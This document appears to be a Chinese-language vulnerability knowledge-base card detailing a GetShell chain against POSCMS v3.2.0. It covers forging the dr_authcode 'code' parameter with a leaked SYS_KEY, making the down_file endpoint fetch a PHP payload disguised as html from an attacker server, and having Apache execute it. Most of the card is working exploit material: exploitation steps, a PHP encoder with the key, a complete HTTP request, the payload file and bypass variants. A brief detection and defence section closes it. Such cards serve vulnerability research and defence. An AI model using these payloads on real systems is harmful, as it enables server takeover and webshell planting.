---
id: web-php-rce-poscms-downfile-dr-authcode-forge-html-upload-addhandler-getshell
title: POSCMS 已知 SYS_KEY 伪造 dr_authcode 的 code 参数放行 html 扩展名：SSRF 拉取攻击者含 PHP 的 html 落盘，Apache AddHandler .html 解析后 GetShell
type: scenario
domain: web
path: web/php/rce
technique: poscms-dr-authcode-forge-html-extension-upload-addhandler-php-getshell
tags:
- rce
- getshell
- php
- poscms
- authcode
- codeigniter
- file-upload
- extension-bypass
- apache
- addhandler
- ssrf
- cms
affected_versions: POSCMS v3.2.0（2018.11.27）
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:32:58+08:00'
  notes: 已对照原文与截图核对：SYS_KEY 截图值经重算 dr_authcode(1|html,|0, ENCODE) 与原文输出 22d7Qrdws88/R/uETpWlvY/PFNTYzvs/QNj5PBa66veNDlECqpM 一致，据此把卡中误读的 SYS_KEY（原写 poscms@2ef112c2…）订正为 poscms2e0f1c2675dd3e2f4d97a7db18812662；code 伪造、haha.html OOB、响应 id 14/bc5b553641.html、php.conf AddHandler php5-script .php .html（原文为复现添加）、phpinfo PHP 5.5.38 均与原文/截图一致；affected_versions 按原文明确版本 POSCMS v3.2.0（2018.11.27）保留；dedup 判 new；未复跑。
url: /docs/web/php/rce/web-php-rce-poscms-downfile-dr-authcode-forge-html-upload-addhandler-getshell/
draft: false
kb_aliases:
- POSCMS GetShell
- dr_authcode 伪造
- code 参数伪造
- html 扩展名上传 GetShell
- Apache AddHandler .html
- down_file GetShell
- PHP 代码藏 html 上传
- SYS_KEY 伪造 authcode
---

## 一句话结论

POSCMS `down_file` 的 `code` 参数是 `dr_authcode` 可逆加密的 `size|ext|path` 串；拿到 `config/system.php` 里的 `SYS_KEY` 后可在本地用同一对 `dr_authcode(...,'ENCODE')` 造出 `code` 让解密结果变成 `1|html,|0`（放行 `html` 扩展名、`$path='0'` 落默认 `uploadfile/年月/`），再让接口用 `file=http://攻击者/haha.html` 把含 `<?php ...?>` 的 html 抓回落盘；若 Apache 的 `php.conf` 把 `.html` 加进了 `AddHandler php5-script`（`AddHandler php5-script .php .html`），访问该 html 即由 mod_php 解析执行，GetShell。

## 原理

- **`dr_authcode` 可逆**（`diy/dayrui/helpers/function_helper.php`）：`$key=md5($key ? $key : SYS_KEY)`，`$keya = md5(substr($key,0,16))`、`$keyb = md5(substr($key,16,16))`；ENCODE 时 `$keyc = substr(md5(microtime()), -$key_length)` 放密文前 4 位，`$cryptkey = $keya.md5($keya.$keyc)`，主体是 randkey+MD5 序列的异或（运行密钥流）再 base64；DECODE 则取前 4 位作 `$keyc`、`base64_decode(substr($string,$keyc_length))` 后同法异或。知道 `SYS_KEY` 就能编造任意可被服务端 `dr_authcode($p['code'],'DECODE')` 还原的字符串。
- **`code` 解密结果 `list($size,$ext,$path) = explode('|',...)`**：`$ext` 是逗号分隔的扩展名白名单（`html,` → `['html','']`，放行 html 与空扩展名）；`$path` 为字符串 `'0'` 在 PHP 中为 falsy → 走 `SYS_UPLOAD_PATH.'/'.date('Ym')` 即 `uploadfile/年月/`；`$size='1'` 通过会员附件空间判断。
- **抓取与落盘**：`$furl = $this->input->post('file')`；`dr_catcher_data($furl)` 用 `file_get_contents`/curl 抓取（可访问攻击者的 `http://…/haha.html`，OOB）；`$fileext` 由 `$furl` 取到 `html`，在 `$exts` 白名单内且 `!= 'php'` → `file_put_contents($path.$filename.'.'.$fileext, $file)`，文件名 = `substr(md5(time()),0,7).rand(100,999)`；响应返回 `{"status":1,"id":14,"name":"bc5b553641.html"}`。
- **为什么 html 能执行**：CentOS 默认 `/etc/httpd/conf.d/php.conf` 只把 `.php` 交 `php5-script` 处理（`AddHandler php5-script .php`、`AddType text/html .php`）；原文为复现把 `.html` 加进 `AddHandler php5-script .php .html`（附 `AddType text/html .php .html`），于是 `uploadfile/201904/bc5b553641.html` 被 mod_php 当作 PHP 解析，`<?php echo phpinfo();?>` 直接显示 PHP 5.5.38 的 phpinfo 页。
- **时效**：原文提示 `dr_authcode` 加密结果可能有时效性，失败时重新生成 `code`；另外整条链的前置是能读到 `SYS_KEY`（例如同接口 `file://…/config/system.php#.` 任意文件读）。

## 触发条件

- POSCMS v3.2.0 会员 `down_file` 接口可达（会员登录即可，满足 `uid` 与上传权限）。
- 已知 `SYS_KEY`（config/system.php 任意文件读泄漏、备份泄漏等），能本地调用 `dr_authcode` ENCODE（有源码即可）。
- 上传目录 `uploadfile/` 可写且可经 Web 访问。
- 服务器（Apache + mod_php）会把 `.html` 当 PHP 执行（`AddHandler … .php .html` / `AddType application/x-httpd-php .html` 等配置）。
- 攻击者能提供被服务器拉取的 HTTP 资源（OOB），或 `file=` 指向可控内容。
- 白名单可通过 `code` 伪造放宽（本例 `html,`）。

## 利用步骤

1. 先读 `config/system.php` 拿 `SYS_KEY`（关联卡：`file=file:///…/config/system.php#.`），原文示例 `SYS_KEY` 为 `poscms2e0f1c2675dd3e2f4d97a7db18812662`。
2. 本地复刻 `dr_authcode`（拷 `diy/dayrui/helpers/function_helper.php` 里的代码到单独 php 文件并填入 `SYS_KEY`），以 `ENCODE` 计算参数 `1|html,|0`：
   原文输出示例 `22d7Qrdws88/R/uETpWlvY/PFNTYzvs/QNj5PBa66veNDlECqpM`。
3. 在攻击者 HTTP 服务器放 `haha.html`，内容为 PHP webshell/phpinfo：`<?php echo phpinfo();?>`。
4. 提交：
   ```
   POST /index.php?s=member&c=api&m=down_file&ajax=1
   file=http://10.10.10.1/haha.html&url=code=<第2步的 code>
   ```
   响应 `{"status":1,"id":14,"name":"bc5b553641.html"}`。
5. 访问 `http://target/uploadfile/201904/bc5b553641.html` → `AddHandler` 把 .html 交 PHP 解析（看到 phpinfo），换 webshell 即 GetShell。
6. 若失败排查：`code` 过期重算；Apache 是否把 `.html` 交 PHP（`/etc/httpd/conf.d/php.conf` 加 `AddHandler php5-script .php .html`）；扩展名是否被白名单放行。

## PoC

```php
<?php
// 本地 encode.php：拷贝 diy/dayrui/helpers/function_helper.php 的 dr_authcode
// 填入从 config/system.php 读到的 SYS_KEY（原文示例）
define('SYS_KEY', 'poscms2e0f1c2675dd3e2f4d97a7db18812662');
$code = dr_authcode('1|html,|0', 'ENCODE');   // size=1, ext=html,, path=0(->默认 uploadfile/年月/)
echo $code;   // 原文输出: 22d7Qrdws88/R/uETpWlvY/PFNTYzvs/QNj5PBa66veNDlECqpM
```

```http
POST /index.php?s=member&c=api&m=down_file&ajax=1 HTTP/1.1
Host: 10.10.10.129
Content-Type: application/x-www-form-urlencoded
Cookie: <会员登录 cookie>

file=http://10.10.10.1/haha.html&url=code=22d7Qrdws88/R/uETpWlvY/PFNTYzvs/QNj5PBa66veNDlECqpM
```

`haha.html`：

```html
<?php echo phpinfo(); ?>
```

响应：`{"status":1,"id":14,"name":"bc5b553641.html"}` → 访问 `http://10.10.10.129/uploadfile/201904/bc5b553641.html` 得到 phpinfo 页（GetShell）。

注：PoC 按原文请求与输出整理（IP、日期目录、文件名为原文环境取值）；未在本机复跑。

## 变体与关联

- 前置任意文件读（泄漏 `SYS_KEY`）：[[web-generic-ssrf-poscms-downfile-dr-catcher-data-file-protocol-extension-bypass]]。
- 同类“上传后借 Apache 解析扩展名执行”：[[web-generic-file-upload-apache-alternate-php-extension]]、[[web-generic-file-upload-htaccess-handler-override]]、[[web-generic-file-upload-shtml-apache-ssi-exec]]、[[web-php-rce-htaccess-cgi-addhandler-bypass-disable-functions]]；其它 CMS 下载/上传 GetShell：[[web-php-rce-cmseasy-update-admin-downfile-unzip-webshell]]。
- 变体：白名单放行 `phtml`/`php5` 等非 `php` 字面扩展名（代码只额外拦 `$fileext == 'php'`）并看 Apache 是否解析；`file=` 直接用 `data://`/`php://filter` 等提供内容；`$path` 传自定义目录（`$path` 真值会拼在 `SYS_UPLOAD_PATH.'/'.$path.'/'` 后）尝试写到其它位置；把内容写成 `.htaccess` 再上传其它文件（若 `$path`/扩展名可控）。
- 边界：`SYS_KEY` 未知无法造 `code`（只能空扩展名读文件）；Apache 未把 html 交 PHP（默认 CentOS 只有 .php）则 html 只被当静态文本；`uploadfile` 目录禁用脚本执行；`dr_authcode` 时效过期；会员 `is_upload` 权限/空间限制不满足。

## 检测与防御

- 检测：`down_file` 的 `file=` 出现 `http(s)://` 外链、`code=` 不可读结构；`uploadfile/` 下出现含 `<?php` 的 `.html`/异常扩展名；Apache 配置里 `AddHandler php5-script .php .html` 之类变更；会员附件表出现 html 附件。
- 防御：上传目录禁 PHP 执行（`php_flag engine off` / `RemoveHandler` / `SetHandler none` / 独立域名无执行权限）；不保留用户提供的扩展名，服务端强制重命名为安全扩展名；不要用客户端可伪造的 `dr_authcode` 承载扩展名白名单等授权逻辑；`dr_catcher_data` 限制协议与地址；`SYS_KEY` 不泄漏、泄漏后轮换；升级修复版。
